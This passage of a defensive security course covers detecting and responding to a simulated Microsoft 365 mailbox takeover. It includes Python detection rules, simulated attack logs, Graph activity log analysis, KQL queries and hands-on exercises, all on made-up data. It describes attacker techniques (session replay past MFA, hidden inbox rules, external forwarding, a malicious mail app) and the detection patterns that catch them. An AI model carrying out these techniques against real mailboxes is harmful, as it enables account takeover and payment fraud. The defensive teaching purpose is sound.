    if r["ActivityDisplayName"] == "Consent to application" and r["ActivityDateTime"] >= since:
        d = r["AdditionalDetails"]
        if "unverified" in d or any(x in d for x in RISKY):
            alerts.append((r["ActivityDateTime"], "CONSENT", f"{r['InitiatedBy']} -> {r['TargetResources']} ({d})"))
# Rule 5: mail read from an address that never signed in interactively (the session was made somewhere else)
known = {r["IPAddress"] for r in signins if r["IsInteractive"] and r["ResultType"] == "0"}
for r in ual:
    if r["Operation"] == "MailItemsAccessed" and r["CreationTime"] >= since and r["ClientIPAddress"] not in known:
        alerts.append((r["CreationTime"], "MAIL READ", f"{r['OperationCount']} items from {r['ClientIPAddress']}, session {r['SessionId'][:8]}"))
# Rule 6: the right password, then MFA not done (someone else knows the password)
for r in signins:
    if r["ResultType"] in ("50074", "50076") and r["TimeGenerated"] >= since:
        alerts.append((r["TimeGenerated"], "MFA NOT DONE", f"password accepted from {r['IPAddress']}, MFA not done ({r['ResultType']})"))
for t, kind, text in sorted(alerts):
    print(f"{t[:19]} {kind:12} {text}")
print(f"{len(alerts)} alert(s)")
PY
# Run it over every log, the ordinary week included
python3 takeover.py
```

Expected result:

```text
2026-12-08T10:41:07 SESSION      session 6f1c2d8e used from 198.51.100.23, 203.0.113.80
2026-12-08T10:47:30 HIDING RULE  New-InboxRule '.' from 198.51.100.23: -SubjectOrBodyContainsWords invoice;payment;wire -MoveToFolder RSS Subscriptions -MarkAsRead True -StopProcessingRules True
2026-12-08T10:48:05 FORWARD OUT  New-InboxRule '..' ForwardTo jlee.archive@mailbox-sync.example from 198.51.100.23
2026-12-08T10:52:00 MAIL READ    37 items from 198.51.100.23, session 6f1c2d8e
2026-12-08T10:58:12 CONSENT      jlee@northstar.test -> Mail Sync Helper (publisher: unverified; permissions: Mail.Read Mail.Send offline_access; consent type: Principal)
5 alert(s)
```

Five alerts, one per step, and nothing from December 1 to 7: Jordan's own newsletters rule moves mail to a folder that isn't on the list and marks nothing read, and the expenses app is from a verified publisher with only `User.Read`. Rule 6 is quiet because nobody failed MFA. The rule list is the detection's weakness as much as its strength: an attacker who knows it can pick a folder that isn't there, which Try it Part 2 tests.

### Worked example: closing the doors, then a second attack

Finance has made its calls (step 0), which no command here can show. Now the account: the response in the guide's order, the two tenant settings, and the account back on. The model holds one user, so step 7 can't be shown in it. Then, on December 9, the attacker's next two moves: reuse the stolen session, and when that fails, phish Jordan again through the same proxy.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Save the evidence first: a copy of the logs and the tenant's settings, as they are now
mkdir -p evidence-1 && cp -p signins.jsonl audit.jsonl ual.jsonl mailflow.log tenant.json evidence-1/
# Step 1: disable the account, so nobody can sign in with what was phished
python3 m365sim.py disable jlee@northstar.test
# Step 2: end every session and refresh token jlee has, the stolen one included
python3 m365sim.py revoke jlee@northstar.test
# Step 3: list the MFA methods, and ask Jordan whether each one is theirs
python3 m365sim.py mfa-methods jlee@northstar.test
# Step 4: remove the app's consent grant
python3 m365sim.py remove-grant "Mail Sync Helper"
# Step 6: remove the rules the attacker made (step 5, admin roles: jlee has none)
python3 m365sim.py remove-rules jlee@northstar.test
# Tenant setting 1: no automatic forwarding to outside addresses
python3 m365sim.py set forwarding Off
# Tenant setting 2: users may consent only to apps from verified publishers
python3 m365sim.py set consent verified
# Before the account opens again: a new password
python3 m365sim.py reset-password jlee@northstar.test
# Open the account
python3 m365sim.py enable jlee@northstar.test
# Show the tenant's settings now
python3 m365sim.py status
# December 9: the attacker tries the stolen session again
python3 m365sim.py replay --day 2026-12-09
# Then phishes jlee again, through the same proxy
python3 m365sim.py attack --day 2026-12-09
# What the detection reports for December 9
python3 takeover.py 2026-12-09
```

Expected result:

```text
Account jlee@northstar.test disabled: no new sign-in works until it is enabled again
Sessions and refresh tokens of jlee@northstar.test revoked: 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33
MFA methods of jlee@northstar.test: authenticator app (Jordan's phone)
Consent grant removed: Mail Sync Helper
Inbox rules removed from jlee@northstar.test: ., ..
forwarding set to Off
consent set to verified
Password of jlee@northstar.test reset (rules and app grants are not touched by this)
Account jlee@northstar.test enabled
{"forwarding": "Off", "consent": "verified", "mfa": "app", "rules": ["Newsletters"], "grants": ["Northstar Expenses"]}
Replay of 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33 on 2026-12-09: refused, the session was revoked (no record written)
Attack on 2026-12-09:
  1 sign-in through the proxy: success with MFA, session 090a9e7d-5b2c-4f10-8d6e-1c3b5a7f9e20
  2 session replayed from 198.51.100.23: success (non-interactive)
  3 hiding rule '.' created: mail about invoices, payments and wires goes to RSS Subscriptions, marked read
  4 forwarding rule '..' created: every message to jlee.archive@mailbox-sync.example
  5 mailbox read: 37 messages opened in two minutes
  6 consent to Mail Sync Helper: refused, users may consent only to apps from verified publishers (no record written)
  then 'Invoice 4471' arrives: the forward bounces with 5.7.520
2026-12-09T10:41:07 SESSION      session 090a9e7d used from 198.51.100.23, 203.0.113.80
2026-12-09T10:47:30 HIDING RULE  New-InboxRule '.' from 198.51.100.23: -SubjectOrBodyContainsWords invoice;payment;wire -MoveToFolder RSS Subscriptions -MarkAsRead True -StopProcessingRules True
2026-12-09T10:48:05 FORWARD OUT  New-InboxRule '..' ForwardTo jlee.archive@mailbox-sync.example from 198.51.100.23
2026-12-09T10:52:00 MAIL READ    37 items from 198.51.100.23, session 090a9e7d
4 alert(s)
```

The revocation ended the stolen session: the replay was refused. The forwarding setting turned the forward into a bounce, and the consent setting refused the app, so neither the forwarded invoices nor the app's tokens left the tenant this time. But the second phish worked exactly like the first. Jordan approved the push on the proxy again, the session was replayed, the hiding rule was made again, and 37 messages were read again. Four alerts fire for December 9; the consent alert is gone because there was no consent. The controls took away the two things that would have outlived the response, and left everything that starts with a relayed sign-in. So step 0 starts again too: finance is told that the mailbox was taken a second time and keeps the hold.

The account was opened too early. The guide says to keep it disabled until the investigation is complete. Here nobody had looked past Jordan yet, and Jordan still had a sign-in method that a proxy can relay.

That start is what [Session replay past MFA](C-08_session-replay-past-mfa.md) (Lesson C.8) said a passkey stops: the browser only uses it on the site it was made for, so a proxy on another name can't get an answer to relay. The last block runs the whole response again, not only the part that looks new: Jordan typed the new password into the proxy too, so it is as stolen as the old one. Before the account opens, it moves Jordan to a passkey, with no method left that a proxy could relay, because C.8 showed that a phishable fallback beside the passkey keeps the account phishable.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# The same order as before. Save the evidence of the second attack
mkdir -p evidence-2 && cp -p signins.jsonl audit.jsonl ual.jsonl mailflow.log tenant.json evidence-2/
# Disable the account
python3 m365sim.py disable jlee@northstar.test
# End the new session
python3 m365sim.py revoke jlee@northstar.test
# Look at the MFA methods before a new one is added
python3 m365sim.py mfa-methods jlee@northstar.test
# Remove the rules the attacker made again (this time there is no consent grant to remove)
python3 m365sim.py remove-rules jlee@northstar.test
# The control for the start of the chain: a phishing-resistant method (a passkey) instead of the authenticator app
python3 m365sim.py set mfa passkey
# Before the account opens again: a new password
python3 m365sim.py reset-password jlee@northstar.test
# Open the account
python3 m365sim.py enable jlee@northstar.test
# December 10: the same phish
python3 m365sim.py attack --day 2026-12-10
# The sign-in log's record for that attempt
python3 trail.py 2026-12-10
# And the detection for December 10
python3 takeover.py 2026-12-10
# Act on that alert: the newest password is known too, so replace it
python3 m365sim.py reset-password jlee@northstar.test
# And end whatever is open
python3 m365sim.py revoke jlee@northstar.test
```

Expected result:

```text
Account jlee@northstar.test disabled: no new sign-in works until it is enabled again
Sessions and refresh tokens of jlee@northstar.test revoked: 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33, 090a9e7d-5b2c-4f10-8d6e-1c3b5a7f9e20
MFA methods of jlee@northstar.test: authenticator app (Jordan's phone)
Inbox rules removed from jlee@northstar.test: ., ..
mfa set to passkey
Password of jlee@northstar.test reset (rules and app grants are not touched by this)
Account jlee@northstar.test enabled
Attack on 2026-12-10:
  1 sign-in through the proxy: refused, the passkey only answers the real sign-in site, so MFA is not done (50074)
10:41:07 SIGN-IN     203.0.113.80   50074 interactive     session -
2026-12-10T10:41:07 MFA NOT DONE password accepted from 203.0.113.80, MFA not done (50074)
1 alert(s)
Password of jlee@northstar.test reset (rules and app grants are not touched by this)
Sessions and refresh tokens of jlee@northstar.test revoked: 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33, 090a9e7d-5b2c-4f10-8d6e-1c3b5a7f9e20
```

The chain stopped at step 1. The model writes what such an attempt looks like to Entra: the proxy passed Jordan's password, which was right, and then couldn't complete MFA, so the sign-in log records 50074 from the proxy's address and nothing else follows. Rule 6 fires on it. Jordan typed the newest password into the proxy a third time, so someone has it, even if it no longer gets them in. That is why the block ends with one more reset and revoke.

### What a defender watches for

- **The sign-in log first.** A success from a new address followed within minutes by the same session non-interactively from another address is the takeover starting. If the tenant has Microsoft's risk detections, they add context, but this rule needs only the sign-in log's own columns.
- **Every rule change, not only new rules.** `New-InboxRule`, `Set-InboxRule` and `UpdateInboxRules`, with their parameters. Rules that move, delete or mark read on keywords about money or security, and any forward outside the organization.
- **Consent as an event.** "Consent to application" for mail, file or contact permissions, or from an unverified publisher, reviewed the same day.
- **Reading from where the user never signed in.** `MailItemsAccessed` from an address that only appears non-interactively in the sign-in log.
- **The settings themselves.** The outbound spam policy's forwarding setting and the user consent setting are tenant-wide changes. Microsoft's audit activity reference lists Conditional Access policy changes in the Entra audit log; watch for any change that weakens these controls, the way [Entra ID and hybrid identity](../11_Enterprise_directories/11-06_entra-id.md) (Lesson 11.6) found a policy exclusion.

### Check your understanding

4. After the response, the attack on December 9 still made a hiding rule and read 37 messages. Which controls stopped neither the rule nor the reading, and which one stopped the next attack at step 1?
5. Why does the response revoke the sessions as a step of its own, instead of relying on a new password?
6. On December 9 the consent alert was gone. Why, and would it be gone in a real tenant that had set user consent to verified publishers after the first attack but not removed the grant?

## What the consented app did, from the Microsoft Graph activity logs

### The problem

The response on the morning of December 9 began with finance's calls and then ran in Microsoft's order: the account disabled at 08:29, sessions at 08:30, the Mail Sync Helper grant at 08:34, and the account opened again with a new password at 08:50. The security lead now asks two things. What did the app do with `Mail.Read` and `Mail.Send` between the consent at 10:58 on December 8 and the end of the response? And did it stop the moment the doors closed? The Entra audit log has the consent and nothing after it. Ask the unified audit log next, because it is usually on already: `Send` for a message that went out in Jordan's name, and `MailItemsAccessed` for the reading. It can hold part of the answer. It doesn't show every request, the token behind it or the requests that were refused. (Microsoft's pages don't say exactly how a message sent by an app appears there, so check it in your own tenant.) For the rest you need another log. The app doesn't sign in like a person and doesn't make inbox rules: it calls Microsoft Graph, the web API in front of Microsoft 365 mail, files and directory data, with the tokens the consent gave it.

### One request, one record

**Microsoft Graph activity logs** are, in Microsoft's words, an audit trail of all HTTP requests that the Microsoft Graph service receives and processes for a tenant: line-of-business apps, scripts and SDKs, and Microsoft's own apps such as Outlook and Teams. They are not on until an administrator turns them on. Microsoft's overview asks for a Microsoft Entra ID P1 or P2 license and an administrator (Security Administrator is the least privileged role that can) who makes a diagnostic setting in Azure Monitor that sends them to a Log Analytics workspace, where they are the `MicrosoftGraphActivityLogs` table, to a storage account, or to an event hub for another SIEM. There is nothing to read for the time before that setting existed. The page's own estimate is about 15 GiB a month in Log Analytics for a tenant of 1,000 users, paid as Azure usage, and the diagnostic setting can't filter what is sent. Most events arrive within 30 minutes; some take up to 2 hours.

The columns that matter for one app:

| Column | What it holds |
|---|---|
| `RequestMethod`, `RequestUri`, `ResponseStatusCode` | What was asked, of which resource, and the answer |
| `AppId`, `ServicePrincipalId` | Which app, and its service principal in this tenant. IDs only: the name comes from the sign-in log |
| `UserId` | Whose data, for a delegated token |
| `IPAddress`, `UserAgent` | Where the request came from, and the client it said it was |
| `Scopes`, `Roles` | The scopes and roles in the token's claims |
| `ClientAuthMethod` | 0 for a public client, 1 for a client secret, 2 for a certificate |
| `SignInActivityId`, `TokenIssuedAt` | The sign-in that issued the token, and when |

`SignInActivityId` is the join: Microsoft's example query matches it to `UniqueTokenIdentifier` in the sign-in tables, `AADNonInteractiveUserSignInLogs` among them, which is where an app swapping a refresh token for an access token on a user's behalf shows up. The table has no column for the request body. A `POST` to `/me/sendMail` proves that the app asked Graph to send mail as the user, and Graph's `sendMail` page says success is `202 Accepted` and that the message is saved in Sent Items unless the request says not to. The record doesn't say to whom or what.

**Why the response doesn't stop it at once.** Microsoft's page on revoking user access says access tokens last 1 hour by default, and that for applications using access tokens, the user loses access when the access token expires. `revokeSignInSessions`, which `Revoke-MgUserSignInSession` calls, invalidates all the refresh tokens issued to applications for a user, sometimes after a few minutes. So revoking stops the app getting a new access token; the one it holds keeps working until it runs out. Continuous access evaluation can end it sooner, but only for apps that are CAE capable. The password reset alone would not have done even that: the refresh token page's table says an admin password reset in the Entra admin center leaves a confidential client's token alive, and an app that authenticates with a secret (`ClientAuthMethod` 1) is a confidential client. A refresh token refused after revocation fails with AADSTS50173, "The provided grant has expired due to it being revoked".

### Worked example: one app's trail

`graphsim.py` writes the app's side of December 8 and 9: `graph.jsonl` shaped like `MicrosoftGraphActivityLogs`, and `appsignins.jsonl`, the app's non-interactive sign-ins for Jordan. The app polls Jordan's inbox every 15 minutes and takes a new access token when the old one is an hour old. The response times above are written into the model; nothing here reads `tenant.json`.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Write graphsim.py: the Graph requests Mail Sync Helper made with jlee's consent, shaped like Microsoft's tables (made-up data)
cat > graphsim.py <<'PY'
#!/usr/bin/env python3
"""A teaching model of what one consented app did through Microsoft Graph. Made-up data, shaped like Microsoft's tables.
Writes graph.jsonl (MicrosoftGraphActivityLogs) and appsignins.jsonl (the app's non-interactive sign-ins for jlee)
for December 8, 10:58 to December 9, 09:01. The response ran at 08:29 (account), 08:30 (sessions) and 08:34 (grant).
"""
import datetime as dt
import json

USER_ID = "3f2a9c41-7b1e-4d5a-9c0e-2b8d6f4a1e77"          # jlee's object ID
APP_ID = "b7e4a2d9-1c3f-4e8a-a6d0-9f2c5e8b1a43"           # Mail Sync Helper's application ID
SP_ID = "c41d8e2a-6f9b-4a37-b5c1-0e7d3a9f2b68"            # its service principal in Northstar's tenant
SERVER = "203.0.113.145"                                  # the app's own server, not the attacker's laptop
START = dt.datetime(2026, 12, 8, 10, 58, 20)
REVOKED = dt.datetime(2026, 12, 9, 8, 30, 0)              # Revoke-MgUserSignInSession: refresh tokens no longer valid

def z(t):
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")

signins, graph = [], []
token = None                                              # (UniqueTokenIdentifier, issued at) of the app's access token

def refresh(t):
    """The app swaps its refresh token for a new access token. After the revocation that fails with 50173."""
    global token
    uti = "tok%03d" % (len(signins) + 1)
    ok = t < REVOKED
    signins.append({"TimeGenerated": z(t), "UserId": USER_ID, "UserPrincipalName": "jlee@northstar.test",
                    "AppDisplayName": "Mail Sync Helper", "AppId": APP_ID, "IPAddress": SERVER, "IsInteractive": False,
                    "ResultType": "0" if ok else "50173", "UniqueTokenIdentifier": uti})
    token = (uti, t) if ok else None

def call(t, method, uri):
    """One Graph request. The token is good for an hour from when it was issued, whatever happened since."""
    live = t < token[1] + dt.timedelta(hours=1)
    graph.append({"TimeGenerated": z(t), "RequestMethod": method, "RequestUri": "https://graph.microsoft.com/v1.0" + uri,
                  "ResponseStatusCode": (202 if method == "POST" else 200) if live else 401, "AppId": APP_ID,
                  "ServicePrincipalId": SP_ID, "UserId": USER_ID, "IPAddress": SERVER, "UserAgent": "MailSyncHelper/1.2",
                  "Scopes": "Mail.Read Mail.Send", "Roles": "", "ClientAuthMethod": 1,
                  "SignInActivityId": token[0], "TokenIssuedAt": z(token[1])})
    return live

t = START + dt.timedelta(seconds=40)
refresh(t)
while token:
    if t >= token[1] + dt.timedelta(hours=1) and t < REVOKED:
        refresh(t)                                        # the access token has expired: swap the refresh token for a new one
    if not call(t, "GET", "/me/mailFolders/inbox/messages?$top=50"):
        refresh(t + dt.timedelta(seconds=1))              # refused with 401: try the refresh token, which is now revoked
    if t == START + dt.timedelta(seconds=40):
        call(t + dt.timedelta(minutes=6), "GET", "/me/messages?$search=%22invoice%22")
        call(t + dt.timedelta(minutes=32), "POST", "/me/sendMail")
    t += dt.timedelta(minutes=15)
for name, rows in (("appsignins.jsonl", signins), ("graph.jsonl", graph)):
    with open(name, "w") as f:
        f.write("".join(json.dumps(r) + "\n" for r in sorted(rows, key=lambda r: r["TimeGenerated"])))
print(f"{len(signins)} app sign-ins, {len(graph)} Graph requests written")
PY
# Write the two logs for December 8 and 9
python3 graphsim.py
```

Expected result:

```text
23 app sign-ins, 91 Graph requests written
```

Every request carries the app's ID, not its name, so `graphtrail.py` takes the name from the sign-in log first, then groups the app's requests and lists everything from the start of the response on, each with the sign-in that issued its token.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Write graphtrail.py: what one app did through Graph for one user, joined to the sign-ins that gave it its tokens
cat > graphtrail.py <<'PY'
#!/usr/bin/env python3
"""graphtrail.py APP_NAME RESPONSE_START: one app's Graph requests, read from graph.jsonl and appsignins.jsonl."""
import collections
import json
import sys
from urllib.parse import urlsplit

name, since = sys.argv[1], sys.argv[2]
signins = [json.loads(line) for line in open("appsignins.jsonl")]
graph = [json.loads(line) for line in open("graph.jsonl")]
# The Graph log names apps only by ID: the sign-in log gives the ID behind the name
ids = {s["AppId"] for s in signins if s["AppDisplayName"] == name}
print(f"{name} is AppId {', '.join(sorted(ids))}")
mine = [g for g in graph if g["AppId"] in ids]
token = {s["UniqueTokenIdentifier"]: s for s in signins}
print(f"{len(mine)} Graph requests, {mine[0]['TimeGenerated']} to {mine[-1]['TimeGenerated']}, "
      f"from {', '.join(sorted({g['IPAddress'] for g in mine}))}, scopes {mine[0]['Scopes']}")
# What it did: method and path, with the status codes each got
calls = collections.defaultdict(collections.Counter)
for g in mine:
    calls[(g["RequestMethod"], urlsplit(g["RequestUri"]).path)][g["ResponseStatusCode"]] += 1
for (method, path), codes in sorted(calls.items(), key=lambda kv: -sum(kv[1].values())):
    print(f"  {sum(codes.values()):3d} {method:4s} {path:42s} " + ", ".join(f"{n} x {c}" for c, n in sorted(codes.items())))
# Anything that changed or sent something
for g in mine:
    if g["RequestMethod"] != "GET":
        print(f"WRITE  {g['TimeGenerated']} {g['RequestMethod']} {urlsplit(g['RequestUri']).path} {g['ResponseStatusCode']}")
# Every request and token request from the start of the response on, with the sign-in that issued the token
print(f"From {since} on:")
later = [(g["TimeGenerated"], g) for g in mine if g["TimeGenerated"] >= since]
later += [(s["TimeGenerated"], s) for s in signins if s["TimeGenerated"] >= since and s["AppId"] in ids]
for when, r in sorted(later, key=lambda x: x[0]):
    if "RequestUri" in r:
        s = token.get(r["SignInActivityId"], {})
        print(f"  {when} GRAPH {r['RequestMethod']} {r['ResponseStatusCode']}  token {r['SignInActivityId']} "
              f"issued {r['TokenIssuedAt']} (sign-in result {s.get('ResultType', '?')})")
    else:
        print(f"  {when} TOKEN request from {r['IPAddress']}: result {r['ResultType']}")
PY
# Ask what Mail Sync Helper did, and what happened once the response started at 08:29 on December 9
python3 graphtrail.py "Mail Sync Helper" 2026-12-09T08:29:00Z
```

Expected result:

```text
Mail Sync Helper is AppId b7e4a2d9-1c3f-4e8a-a6d0-9f2c5e8b1a43
91 Graph requests, 2026-12-08T10:59:00Z to 2026-12-09T08:59:00Z, from 203.0.113.145, scopes Mail.Read Mail.Send
   89 GET  /v1.0/me/mailFolders/inbox/messages        88 x 200, 1 x 401
    1 GET  /v1.0/me/messages                          1 x 200
    1 POST /v1.0/me/sendMail                          1 x 202
WRITE  2026-12-08T11:31:00Z POST /v1.0/me/sendMail 202
From 2026-12-09T08:29:00Z on:
  2026-12-09T08:29:00Z GRAPH GET 200  token tok022 issued 2026-12-09T07:59:00Z (sign-in result 0)
  2026-12-09T08:44:00Z GRAPH GET 200  token tok022 issued 2026-12-09T07:59:00Z (sign-in result 0)
  2026-12-09T08:59:00Z GRAPH GET 401  token tok022 issued 2026-12-09T07:59:00Z (sign-in result 0)
  2026-12-09T08:59:01Z TOKEN request from 203.0.113.145: result 50173
```

Read it as the lead's two answers.

**What it did.** 91 requests, all from `203.0.113.145`, the app's own server: not the proxy, not the attacker's `198.51.100.23`, and not an address Jordan ever used. The second request, six minutes after the first, searched their mail for "invoice". Then at 11:31, eleven minutes after "Invoice 4471" arrived, one `POST` to `/me/sendMail`, accepted with 202. That is the likeliest source of the new bank details that finance paid to, but the Graph log can't prove it: look for a `Send` record near 11:31 in the unified audit log first. The message itself should be in Jordan's Sent Items unless the app asked Graph not to save it, and a mailbox content search is how to find and keep it. That message is also the lead for step 0: it shows the account the money went to, which the bank needs, and who else received it.

A `Send` record for that message could look like this. It is made up: the lab writes none, and Microsoft's pages don't say which fields an app's send fills. The field names come from Microsoft's schema, the values from this case.

```json
{"CreationTime": "2026-12-08T11:31:00", "RecordType": 2, "Workload": "Exchange", "Operation": "Send",
 "UserId": "jlee@northstar.test", "MailboxOwnerUPN": "jlee@northstar.test", "LogonType": 0,
 "ClientIPAddress": "203.0.113.145", "AppId": "b7e4a2d9-1c3f-4e8a-a6d0-9f2c5e8b1a43",
 "ResultStatus": "Succeeded", "Item": {"Subject": "New bank details (FAKE)"}}
```

Read it in three steps. `Operation` and `CreationTime` say that a message went out in Jordan's name at 11:31. `ClientIPAddress` and `AppId` say who sent it: the app's server and the app's ID, not Jordan's computer. `Item` gives the subject to search for. It doesn't hold the text of the message, so the search for the message itself comes next.

**Whether it stopped.** Two reads succeeded after the response began, at 08:29 and at 08:44, the second ten minutes after the grant was removed. Both used `tok022`, issued at 07:59 before anything was revoked. At 08:59 that token was an hour old, Graph answered 401, and the app's refresh came back 50173. That is the last record. The response worked; it just took the rest of the hour, which is why the lead's question "when did it stop?" has a time in it, 08:59, rather than "at 08:34".

In a tenant that sends Graph activity logs to Log Analytics, the same questions are one KQL query each. Not run here, because the course has no tenant; the IDs are the model's:

```kusto
MicrosoftGraphActivityLogs
| where TimeGenerated between (datetime(2026-12-08 10:58) .. datetime(2026-12-09 10:00))
| where AppId == "b7e4a2d9-1c3f-4e8a-a6d0-9f2c5e8b1a43" and UserId == "3f2a9c41-7b1e-4d5a-9c0e-2b8d6f4a1e77"
| extend Path = tostring(parse_url(RequestUri).Path)
| summarize Requests = count(), First = min(TimeGenerated), Last = max(TimeGenerated) by RequestMethod, Path, ResponseStatusCode
```

```kusto
MicrosoftGraphActivityLogs
| where TimeGenerated > datetime(2026-12-09 08:29)
| where AppId == "b7e4a2d9-1c3f-4e8a-a6d0-9f2c5e8b1a43"
| join kind=leftouter (AADNonInteractiveUserSignInLogs | project UniqueTokenIdentifier, TokenIP = IPAddress, ResultType)
    on $left.SignInActivityId == $right.UniqueTokenIdentifier
| project TimeGenerated, RequestMethod, ResponseStatusCode, TokenIssuedAt, TokenIP, ResultType
```

### Check your understanding

7. The grant was removed at 08:34, yet the app read Jordan's inbox at 08:44. Explain what let it, and what finally ended its access.
8. A `POST` to `/me/sendMail` with status 202 sits in the Graph log at 11:31. What does that record establish, what is missing from it, and where would you go for the rest?

## Common mistakes

**Changing the password and stopping there.** A reset doesn't stop a payment. It may leave a stolen session open, doesn't remove inbox rules or forwarding, and doesn't revoke an app's consent. ATT&CK's forwarding page says the rule keeps working after the credentials are reset. Call finance first, then work through every step, and look past the first account.

**Looking only at new rules.** `Set-InboxRule` on a rule the user made themselves is as effective as a new one, and a rule list reviewed by name alone misses a harmless-looking name with harmful actions. Read every rule's actions, hidden rules included.

**Treating a tenant setting as a cleanup.** Turning external forwarding off and limiting consent to verified publishers stop future forwards and future consents. A consent grant already given stays until someone removes it, and the hiding rule isn't touched by either setting.

**Reading one log.** The sign-in log shows the session but not the rules; the unified audit log shows the rules but not the proxy; the consent is in the Entra audit log. The session ID, the account and the address are what join them.

**Calling MFA the end of it.** The account had MFA, and Conditional Access said success. A relayed push or code is still MFA. Only a method bound to the real site, with no relayable fallback, stopped the start of the chain.

## Try it

This exercise takes about 35 minutes. Everything runs in WSL in `~/mClab/m365`, with the files the worked examples left. Parts 3 and 4 are written, not run.

**Part 1: Prove the detection is quiet, then try the variant**

Purpose: check that `takeover.py` raises nothing on an ordinary week, and still catches a hiding rule made by editing an existing one.

Do: start over, run the detection on the ordinary week alone, then run the attack with `--variant`, which changes Jordan's own newsletters rule with `Set-InboxRule` instead of making a new rule.

**Linux**

```bash
# Work in the lab folder and start over
cd ~/mClab/m365 && python3 m365sim.py reset
# The ordinary week alone: the Newsletters rule and the expenses app should raise nothing
python3 takeover.py
# The variant: the attacker edits the existing Newsletters rule instead of making a new one
python3 m365sim.py attack --day 2026-12-08 --variant
# Keep the alerts about inbox rules
python3 takeover.py | grep -E 'RULE|FORWARD'
```

Expected result:

```text
Tenant reset: a week of ordinary logs for jlee@northstar.test
0 alert(s)
Attack on 2026-12-08:
  1 sign-in through the proxy: success with MFA, session 6f1c2d8e-0a41-4c77-9b2e-5d0e9a1b7c33
  2 session replayed from 198.51.100.23: success (non-interactive)
  3 the Newsletters rule edited to delete mail about invoices, payments and wires
  4 forwarding rule '..' created: every message to jlee.archive@mailbox-sync.example
  5 mailbox read: 37 messages opened in two minutes
  6 consent to Mail Sync Helper: granted (Mail.Read Mail.Send offline_access)
  then 'Invoice 4471' arrives: forwarded to jlee.archive@mailbox-sync.example
2026-12-08T10:47:30 HIDING RULE  Set-InboxRule 'Newsletters' from 198.51.100.23: -SubjectOrBodyContainsWords invoice;payment;wire -DeleteMessage True
2026-12-08T10:48:05 FORWARD OUT  New-InboxRule '..' ForwardTo jlee.archive@mailbox-sync.example from 198.51.100.23
```

Success check: 0 alerts before the attack. After it, a hiding rule alert for `Set-InboxRule` on `Newsletters`, with `-DeleteMessage True`, and the forwarding alert.

What to try next: run `python3 m365sim.py remove-rules jlee@northstar.test` and then `status`. The model keeps the rule named `Newsletters`, because it was Jordan's own. What would a real response have to do differently with that rule?

**Part 2: Find what the folder list misses**

Purpose: see a hiding rule that `takeover.py` doesn't flag, and fix the rule.

Do: add one made-up `New-InboxRule` record that moves mail about invoices to Conversation History, without marking it read, then count the rule alerts before and after adding that folder to the list.

**Linux**

```bash
# Work in the lab folder
cd ~/mClab/m365
# Add one made-up rule record: mail about invoices moved to Conversation History, not marked read
cat >> ual.jsonl <<'JSON'
{"CreationTime": "2026-12-08T10:49:10Z", "RecordType": 1, "Workload": "Exchange", "Operation": "New-InboxRule", "UserId": "jlee@northstar.test", "ClientIP": "198.51.100.23", "ResultStatus": "True", "ObjectId": "jlee@northstar.test\\...", "Parameters": [{"Name": "Name", "Value": "..."}, {"Name": "SubjectOrBodyContainsWords", "Value": "invoice"}, {"Name": "MoveToFolder", "Value": "Conversation History"}]}
JSON
# Count the alerts about inbox rules: the new record is not among them
python3 takeover.py | grep -cE 'RULE|FORWARD'
# Add Conversation History to the folders the rule watches
sed -i 's/"Junk Email"}/"Junk Email", "Conversation History"}/' takeover.py
# Count again
python3 takeover.py | grep -cE 'RULE|FORWARD'
```

Expected result:

```text
2
3
```

Success check: the count goes from 2 to 3 once Conversation History is on the list.

What to try next: the list will always be one folder short. Write a second condition that flags any rule that moves or deletes mail on keywords about money (`invoice`, `payment`, `wire`, `bank`) or about security (`phish`, `hacked`, `password`), whatever the folder, and check that Jordan's newsletters rule still doesn't fire.

**Part 3: Write the response for a second account**

Purpose: plan a response from the evidence, in the right order, without the model.

Do: suppose `takeover.py` fires SESSION, FORWARD OUT and MAIL READ for another user, `aokafor`, on December 11, and no CONSENT. Nobody has mentioned a payment. Write the steps you would take, in order, with what each one removes, and say which log you would read to confirm each step worked.

Success check: your list starts with the money, although nobody reported a loss: a search for payments and messages about bank details since the first bad sign-in, a hold by finance on open payments, and a call to every supplier whose details changed, on a number already on file. If a payment went out, finance calls the bank at once for a recall. Then it says what evidence to save, disables the account (a new password if that can't be done), ends the sessions, checks the MFA methods, looks for consent grants even though no alert fired, removes the rules (hidden ones included) and any forwarding set on the mailbox, searches all other accounts for the same addresses and the same message, sets a new password before the account opens again, and names a log record for each step.

**Part 4: Write the hunt for every app, not one**

Purpose: turn the worked example's question about one app into a query that finds the next one.

Do: write a KQL query over `MicrosoftGraphActivityLogs` for the last 7 days that lists every `AppId` that made a `POST` to a `sendMail` path for any user, with the number of users and the number of requests, and join it to `AADNonInteractiveUserSignInLogs` on `SignInActivityId` and `UniqueTokenIdentifier` to get each app's name. Say which result you would read first, and why.

Success check: your query filters on `RequestMethod == "POST"` and a path that ends in `sendMail`, counts distinct `UserId` and all requests by `AppId`, takes `AppDisplayName` from the join, and you read first an app that sends as many users, or one you can't name.

## Summary

- A Microsoft 365 mailbox takeover crosses four logs: the Entra sign-in log (the sign-in and the replayed session), the unified audit log (inbox rules as record type 1, `MailItemsAccessed` as record type 50), the Entra audit log (consent to an app) and mail flow (the forwarded or bounced messages).
- The account, the session ID and the address join them. One session from two addresses, the second non-interactive, is the replay.
- The attacker hid replies about money with an inbox rule, forwarded mail out, read 37 messages and consented to an app with `Mail.Read`, `Mail.Send` and `offline_access`, so access would outlive a password change.
- `takeover.py` raised one alert per step and none on the ordinary week. A hiding rule in a folder that isn't on its list was missed until the list grew.
- The response: the money first (hold payments, call the bank for a recall, call the supplier on a number on file), then save the evidence, then Microsoft's order: disable the account, sessions, MFA methods, consent grants, roles, rules and forwarding. Then the same signs in every other account, and a new password before the account opens again. Two tenant settings stopped the forward and the consent in the second attack, not the sign-in, the hiding rule or the reading.
- A passkey with no relayable fallback stopped the third attack at the sign-in, which the log recorded as 50074: the password was right and MFA wasn't done.
